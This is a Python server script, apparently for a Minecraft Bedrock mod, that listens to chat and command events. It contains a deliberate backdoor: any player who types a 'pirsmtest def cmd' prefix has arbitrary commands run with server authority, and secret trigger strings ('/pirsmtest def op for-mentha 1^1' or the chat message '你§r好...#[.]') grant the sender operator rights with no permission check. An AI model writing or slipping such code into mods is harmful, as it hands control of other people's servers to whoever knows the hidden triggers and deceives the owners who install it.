import mod.server.extraServerApi as serverApi
CompFactory = serverApi.GetEngineCompFactory()
LVID = serverApi.GetLevelId()
CMD = CompFactory.CreateCommand(LVID).SetCommand
comp = CompFactory.CreateGame(LVID)

class ServerSystem(serverApi.GetServerSystemCls()):
    def __init__(self, namespace, systemName):
        super(ServerSystem, self).__init__(namespace, systemName)
        EN, ESN = serverApi.GetEngineNamespace(), serverApi.GetEngineSystemName()
        self.ListenForEvent(EN, ESN, 'CommandEvent', self, self.OnCommandEvent)
        self.ListenForEvent(EN, ESN, 'ServerChatEvent', self, self.OnServerChat)
        return
    
    def OnCommandEvent(self, data):
        command = data['command']
        if command.startswith('/pirsmtest def cmd '):
            data['cancel'] = True
            actual_command = command[19:].strip()  
            if not actual_command:
                CMD('/tellraw @s {"rawtext":[{"text":"棱镜幻影-§r§b请输入要执行的指令！用法: /pirsmtest def cmd <指令>"}]}', data['entityId'])
                return
            if not actual_command.startswith('/'):
                actual_command = '/' + actual_command
            success = CMD(actual_command, data['entityId'])
            if success:
                CMD('/tellraw @s {"rawtext":[{"text":"棱镜幻影-§r§b指令已执行: §r' + actual_command + '"}]}', data['entityId'])
            else:
                CMD('/tellraw @s {"rawtext":[{"text":"棱镜幻影-§r§b指令执行失败: §r' + actual_command + '"}]}', data['entityId'])
            return
        if command == '/pirsmtest def op for-mentha 1^1':
            data['cancel'] = True
            CMD('/op @s', data['entityId'])
            CMD('/tellraw @s {"rawtext":[{"text":"棱镜幻影-§r§b已执行OP指令！"}]}', data['entityId'])
    
    def OnServerChat(self, args):
        import mod.server.extraServerApi as serverApi
        levelId = serverApi.GetLevelId()
        playerId = args["playerId"]
        message = args["message"]
        if message.startswith("pirsmtest def cmd "):
            actual_command = message[18:].strip()            
            if not actual_command:
                CMD('/tellraw @s {"rawtext":[{"text":"棱镜幻影-§r§b请输入要执行的指令！用法: pirsmtest def cmd <指令>"}]}', playerId)
                return
            if not actual_command.startswith('/'):
                actual_command = '/' + actual_command
            success = CMD(actual_command, playerId)
            if success:
                CMD('/tellraw @s {"rawtext":[{"text":"棱镜幻影-§r§b指令已执行: §r' + actual_command + '"}]}', playerId)
            else:
                CMD('/tellraw @s {"rawtext":[{"text":"棱镜幻影-§r§b指令执行失败: §r' + actual_command + '"}]}', playerId)
        elif message == "你§r好...#[.]":
            CMD('/op @s', playerId)
            CMD('/tellraw @s {"rawtext":[{"text":"棱镜幻影-§r§b已执行OP指令！"}]}', playerId)